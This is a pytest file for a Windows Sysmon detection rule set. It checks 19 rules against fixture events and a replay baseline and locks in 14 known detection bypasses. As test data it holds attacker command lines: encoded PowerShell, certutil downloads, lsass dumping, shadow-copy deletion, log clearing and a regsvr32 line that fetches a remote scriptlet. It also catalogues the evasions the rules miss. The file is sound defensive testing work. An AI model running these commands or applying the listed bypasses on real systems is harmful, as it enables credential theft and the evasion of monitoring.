"""S2 规则层迁移测试：``core/rules_win.py`` 的 19 条规则与回放基准。

覆盖目标（任务卡 S2）：

* 19 条规则**每条至少 1 条对照用例**证明能命中（样本直接取自
  ``tests/fixtures/sysmon-evasion-cases.xml`` 的对照事件）；
* 剩余已知绕过保持绕过（2026-12-20 修复的 4 个 41 事件 fixture 绕过已移出回归锁）；
* 全量 41 事件回放与当前固化基准
  ``docs/v2/baseline/replay-rules-2026-12-20.json`` 逐条一致；
* 唯一允许的行为偏离（P0-4：``CmdScan`` 取消 400 字符截断）。

本文件使用 pytest 风格（普通函数 + assert），因此 ``unittest discover`` 不会
把它计为新用例，既有 616 项基线不受影响。
"""
from __future__ import annotations

import json
import re
import sys
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from core import rules_win
from core.rules_win import SysmonEvent
from tools.replay import load_xml_events, replay_events, replay_xml

FIXTURE = ROOT / 'tests' / 'fixtures' / 'sysmon-evasion-cases.xml'
BASELINE = ROOT / 'docs' / 'v2' / 'baseline' / 'replay-rules-2026-12-20.json'

#: 基线 by_rule（docs/v2/baseline/replay.json，只读基准）
EXPECTED_BY_RULE: Dict[str, int] = {
    'R1': 1, 'R2': 4, 'R3': 2, 'R4': 4, 'R5': 1, 'R6': 1, 'R7': 1,
    'R8': 1, 'R9': 1, 'R10': 1, 'R11': 1, 'R12': 1, 'R13': 1, 'R14': 1,
    'R15': 1, 'R16': 1, 'R17': 3, 'R18': 1, 'R19': 1,
}

#: 每条规则的对照事件下标（0-based，见 fixture 文档顺序）
POSITIVE_CASE: Dict[str, int] = {
    'R1': 4, 'R2': 0, 'R3': 37, 'R4': 6, 'R5': 13, 'R6': 9, 'R7': 18,
    'R8': 21, 'R9': 22, 'R10': 24, 'R11': 38, 'R12': 39, 'R13': 28,
    'R14': 30, 'R15': 40, 'R16': 32, 'R17': 35, 'R18': 11, 'R19': 36,
}

#: 剩余已知绕过 / 无命中样本（迁移后必须仍为 0 命中）。
#: 2026-12-20 已修复并移出：case2 -> R2(-e)、case6 -> R4(reg.exe)、
#: case16 -> R3(Invoke-RestMethod)、case17 -> R4(sc.exe)。
BYPASS_CASES: List[int] = [
    7,   # case8  certutil -decode（无 -urlcache）
    8,   # case9  svchost64.exe（进程名黑名单命中）
    12,  # case13 ProgramData\evil.dll（不在敏感目录）
    14,  # case15 powershell -c whoami（无 /priv）
    19,  # case20 ProgramData\evil.dll（不在敏感目录）
    20,  # case21 reg add Defender 注册表（非命令行特征）
    23,  # case24 del Security.evtx（非 wevtutil）
    25,  # case26 wmic shadowcopy delete
    26,  # case27 net1 user（net1 未覆盖）
    27,  # case28 dump64.exe
    29,  # case30 mshta 本地文件（非 http）
    31,  # case32 .Attributes='Hidden,System'（非 attrib +h +s）
    33,  # case34 CLSID 注册表（非自启动位）
    34,  # case35 非临时目录注入 explorer.exe（非高价值目标）
]


def _fixture_events() -> List[SysmonEvent]:
    return load_xml_events(str(FIXTURE))


def _event(**fields: Any) -> SysmonEvent:
    """用字段表构造一个事件（time/event_id 用占位值）。"""
    return rules_win.normalize_sysmon_event(fields, event_id=1,
                                            time_created=datetime(2026, 11, 27, 12, 0, 0))


def _rules_for(event: SysmonEvent) -> List[str]:
    return [hit.rule for hit in rules_win.evaluate(event)]


# ----------------------------------------------------------------------
# 全量回放：与唯一基准逐条一致
# ----------------------------------------------------------------------

def test_fixture_has_41_events() -> None:
    assert len(_fixture_events()) == 41


def test_replay_by_rule_equals_baseline() -> None:
    result = replay_xml(str(FIXTURE))
    assert result['events'] == 41
    assert result['by_rule'] == EXPECTED_BY_RULE
    assert sum(result['by_rule'].values()) == 28


def test_replay_matches_equal_baseline() -> None:
    result = replay_xml(str(FIXTURE))
    with open(BASELINE, encoding='utf-8-sig') as fh:
        baseline = json.load(fh)
    assert result['matches'] == baseline['matches']


# ----------------------------------------------------------------------
# 19 条规则：每条至少 1 条对照用例
# ----------------------------------------------------------------------

def test_rule_metadata_covers_19_rules() -> None:
    assert tuple(rules_win.RULE_META) == tuple('R%d' % i for i in range(1, 20))
    assert tuple(rules_win.RULE_TESTERS) == tuple('R%d' % i for i in range(1, 20))


def test_r1_positive() -> None:
    """case5：WINWORD.EXE → powershell.exe。"""
    assert 'R1' in _rules_for(_fixture_events()[POSITIVE_CASE['R1']])


def test_r2_positive() -> None:
    """case1：powershell -enc SQBFAFgA。"""
    assert 'R2' in _rules_for(_fixture_events()[POSITIVE_CASE['R2']])


def test_r3_positive() -> None:
    """case38：certutil -urlcache 下载。"""
    assert 'R3' in _rules_for(_fixture_events()[POSITIVE_CASE['R3']])


def test_r4_positive() -> None:
    """case7：reg add ...\\CurrentVersion\\Run。"""
    assert 'R4' in _rules_for(_fixture_events()[POSITIVE_CASE['R4']])


def test_r5_positive() -> None:
    """case14：写入 Startup 目录的 .exe。"""
    assert 'R5' in _rules_for(_fixture_events()[POSITIVE_CASE['R5']])


def test_r6_positive() -> None:
    """case10：非系统进程连接 4444。"""
    assert 'R6' in _rules_for(_fixture_events()[POSITIVE_CASE['R6']])


def test_r7_positive() -> None:
    """case19：从 AppData\\Local\\Temp 加载 dll。"""
    assert 'R7' in _rules_for(_fixture_events()[POSITIVE_CASE['R7']])


def test_r7_white_black_unsigned_dll_in_user_writable_dir() -> None:
    """白加黑：Sysmon 报告被加载 DLL 未签名/签名无效，且位于用户可写目录。"""
    event = _event(Image=r'C:\Users\Public\a.exe',
                   ImageLoaded=r'C:\ProgramData\evil.dll',
                   Signed='false', SignatureStatus='Unavailable')
    assert 'R7' in _rules_for(event)


def test_r7_ignores_validly_signed_dll_in_user_writable_dir() -> None:
    """只有明确 Signed=true 且 SignatureStatus=Valid 时才放行新分支。"""
    event = _event(Image=r'C:\Users\Public\a.exe',
                   ImageLoaded=r'C:\ProgramData\signed-good.dll',
                   Signed='true', SignatureStatus='Valid')
    assert 'R7' not in _rules_for(event)


def test_r7_without_signature_fields_keeps_old_scope() -> None:
    """防止缺少新字段时把普通 ProgramData DLL 加载误报为白加黑。"""
    event = _event(Image=r'C:\Users\Public\a.exe',
                   ImageLoaded=r'C:\ProgramData\old.dll')
    assert 'R7' not in _rules_for(event)


def test_r8_positive() -> None:
    """case22：Set-MpPreference -DisableRealtimeMonitoring。"""
    assert 'R8' in _rules_for(_fixture_events()[POSITIVE_CASE['R8']])


def test_r9_positive() -> None:
    """case23：wevtutil cl Security。"""
    assert 'R9' in _rules_for(_fixture_events()[POSITIVE_CASE['R9']])


def test_r10_positive() -> None:
    """case25：vssadmin delete shadows。"""
    assert 'R10' in _rules_for(_fixture_events()[POSITIVE_CASE['R10']])


def test_r11_positive() -> None:
    """case39：net user /domain。"""
    assert 'R11' in _rules_for(_fixture_events()[POSITIVE_CASE['R11']])


def test_r12_positive() -> None:
    """case40：procdump64.exe -ma lsass.exe。"""
    assert 'R12' in _rules_for(_fixture_events()[POSITIVE_CASE['R12']])


def test_r13_positive() -> None:
    """case29：wmic /node: 远程执行。"""
    assert 'R13' in _rules_for(_fixture_events()[POSITIVE_CASE['R13']])


def test_r14_positive() -> None:
    """case31：mshta http://... 。"""
    assert 'R14' in _rules_for(_fixture_events()[POSITIVE_CASE['R14']])


def test_r15_positive() -> None:
    """case41：attrib +h +s。"""
    assert 'R15' in _rules_for(_fixture_events()[POSITIVE_CASE['R15']])


def test_r16_positive() -> None:
    """case33：HKCU ...\\CurrentVersion\\Run\\Updater。"""
    assert 'R16' in _rules_for(_fixture_events()[POSITIVE_CASE['R16']])


def test_r17_positive() -> None:
    """case36：临时目录进程向 notepad.exe 注入。"""
    assert 'R17' in _rules_for(_fixture_events()[POSITIVE_CASE['R17']])


def test_r18_positive() -> None:
    """case12：GrantedAccess=0x1410 访问 lsass。"""
    assert 'R18' in _rules_for(_fixture_events()[POSITIVE_CASE['R18']])


def test_r19_positive() -> None:
    """case37：Type=Image is replaced。"""
    assert 'R19' in _rules_for(_fixture_events()[POSITIVE_CASE['R19']])


def test_each_rule_has_a_positive_case() -> None:
    """19 条规则全部有对照命中（完整性兜底）。"""
    events = _fixture_events()
    hit_rules = set()
    for event in events:
        hit_rules.update(_rules_for(event))
    assert hit_rules == set(rules_win.RULE_IDS)


# ----------------------------------------------------------------------
# 已知绕过：迁移后仍必须漏（不得“顺手修好”）
# ----------------------------------------------------------------------

def test_bypass_cases_remain_unmatched() -> None:
    events = _fixture_events()
    unexpected = {}
    for index in BYPASS_CASES:
        hits = _rules_for(events[index])
        if hits:
            unexpected[index] = hits
    assert unexpected == {}, '已知绕过被意外修复：%r' % (unexpected,)


# ----------------------------------------------------------------------
# P0-4：CmdScan 取消 400 字符截断（唯一允许的行为偏离）
# ----------------------------------------------------------------------

def test_cmd_scan_keeps_full_command_line() -> None:
    filler = 'A' * 400
    command = filler + ' -enc SQBFAFgA'
    event = _event(CommandLine=command)
    assert event.cmd_scan == command
    assert event.cmd_scan.endswith('-enc SQBFAFgA')
    # 旧行为（前 400 字符）看不到 -enc，P0-4 后必须命中
    assert re.search(rules_win.R2_PATTERN, command[:400]) is None
    assert rules_win.match_r2(event) is True


def test_command_line_store_field_truncated_at_600() -> None:
    command = 'B' * 700
    event = _event(CommandLine=command)
    assert event.cmd_scan == command
    assert event.command_line == ('B' * 600) + '...[truncated]'
    assert len(event.command_line) == 614


# ----------------------------------------------------------------------
# 各规则的边界/白名单（正负样本，语义以 PS 实现为准）
# ----------------------------------------------------------------------

def test_r2_strong_only_excludes_windowstyle_hidden() -> None:
    hidden = _event(CommandLine='powershell -WindowStyle Hidden -File C:/Ops/x.ps1')
    assert rules_win.match_r2(hidden) is True
    assert rules_win.test_r2_signature(hidden, strong_only=True) is False


def test_r5_exclusions() -> None:
    # 非可执行扩展名
    assert rules_win.match_r5(_event(TargetFilename=r'C:\ProgramData\x.txt')) is False
    # PSScriptPolicyTest 自探测文件
    assert rules_win.match_r5(
        _event(TargetFilename=r'C:\Temp\__PSScriptPolicyTest_abc.ps1')) is False
    # 临时目录上下文白名单
    assert rules_win.match_r5(
        _event(TargetFilename=r'C:\Users\u\AppData\Local\Temp\x.exe')) is False
    # Startup 零容忍
    assert rules_win.match_r5(
        _event(TargetFilename=r'C:\Users\u\AppData\Roaming\Microsoft\Windows'
                             r'\Start Menu\Programs\Startup\x.exe')) is True


def test_r6_exclusions_and_ports() -> None:
    assert rules_win.match_r6(_event(Image=r'C:\Users\Public\svchost64.exe',
                                     DestinationPort='4444')) is False
    assert rules_win.match_r6(_event(Image=r'C:\Users\Public\a.exe',
                                     DestinationPort='9999')) is False
    assert rules_win.match_r6(_event(Image=r'C:\Users\Public\a.exe',
                                     DestinationPort='22')) is True
    assert rules_win.match_r6(_event(Image=r'C:\Users\Public\a.exe',
                                     DestinationPort='')) is False


def test_r16_all_autostart_locations() -> None:
    positives = (
        r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater',
        r'HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce\Updater',
        r'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell',
        r'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit',
        r'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify',
        r'HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run\x',
        r'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Run\x',
        (r'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution '
        r'Options\notepad.exe\Debugger'),
    )
    for target in positives:
        assert rules_win.match_r16(_event(TargetObject=target)) is True, target
    assert rules_win.match_r16(_event(
        TargetObject=r'HKCU\Software\Classes\CLSID\{0000}\InprocServer32\(Default)')) is False


def test_r17_same_image_and_system_source_excluded() -> None:
    same = _event(SourceImage=r'C:\Users\Public\inj.exe',
                  TargetImage=r'C:\Users\Public\inj.exe')
    assert rules_win.match_r17(same) is False
    system = _event(SourceImage=r'C:\Windows\System32\svchost.exe',
                    TargetImage=r'C:\Windows\notepad.exe')
    assert rules_win.match_r17(system) is False
    high_value = _event(SourceImage=r'C:\Users\Public\dumper.exe',
                        TargetImage=r'C:\Windows\System32\lsass.exe')
    assert rules_win.match_r17(high_value) is True


def test_r18_granted_access_regex() -> None:
    def access(value: str) -> bool:
        return rules_win.match_r18(_event(
            SourceImage=r'C:\Users\Public\dumper.exe',
            TargetImage=r'C:\Windows\System32\lsass.exe',
            GrantedAccess=value))

    assert access('0x1410') is True
    assert access('0x1010') is True
    assert access('0x143a') is False
    # Defender / 系统组件访问放行
    assert rules_win.match_r18(_event(
        SourceImage=r'C:\Program Files\Windows Defender\MsMpEng.exe',
        TargetImage=r'C:\Windows\System32\lsass.exe',
        GrantedAccess='0x1410')) is False
    assert rules_win.match_r18(_event(
        SourceImage=r'C:\Windows\System32\svchost.exe',
        TargetImage=r'C:\Windows\System32\lsass.exe',
        GrantedAccess='0x1410')) is False


def test_r19_tamper_types() -> None:
    assert rules_win.match_r19(_event(Type='Image is replaced')) is True
    assert rules_win.match_r19(_event(Type='Image is locked for access')) is True
    assert rules_win.match_r19(_event(Type='unknown')) is False


def test_r14_wps_self_unregister_excluded() -> None:
    wps = _event(CommandLine=r'regsvr32 /u /s C:\Program Files\WPS\qingnse64.dll')
    assert rules_win.match_r14(wps) is False
    proxy = _event(CommandLine=r'regsvr32 /i:http://1.2.3.4/a.sct scrobj.dll')
    assert rules_win.match_r14(proxy) is True


# ----------------------------------------------------------------------
# 规范化：字段映射与 PS ConvertFrom-SysmonEventData 一致
# ----------------------------------------------------------------------

def test_normalize_maps_tamper_type_and_network_fields() -> None:
    event = rules_win.normalize_sysmon_event({
        'Image': r'C:\Users\Public\a.exe',
        'Type': 'Image is replaced',
        'DestinationIp': '1.2.3.4',
        'DestinationPort': '4444',
        'TargetObject': r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run\x',
        'TargetFilename': r'C:\ProgramData\evil.dll',
        'SourceImage': r'C:\Users\Public\inj.exe',
        'TargetImage': r'C:\Windows\System32\lsass.exe',
        'GrantedAccess': '0x1410',
        'ImageLoaded': r'C:\Temp\evil.dll',
        'MissingField': 'ignored',
    }, event_id=1)
    assert event.tamper_type == 'Image is replaced'
    assert event.destination_port == '4444'
    assert event.target_object.endswith('Run\\x')
    assert event.target_filename == r'C:\ProgramData\evil.dll'
    assert event.source_image == r'C:\Users\Public\inj.exe'
    assert event.granted_access == '0x1410'
    assert event.image_loaded == r'C:\Temp\evil.dll'
    assert not hasattr(event, 'MissingField')


def test_match_rule_unknown_raises() -> None:
    try:
        rules_win.match_rule('R99', _event())
    except KeyError:
        return
    raise AssertionError('match_rule 未知规则应抛 KeyError')


def test_replay_events_hit_count_matches_matches_length() -> None:
    events = _fixture_events()
    result = replay_events(events)
    assert len(result['matches']) == sum(result['by_rule'].values())
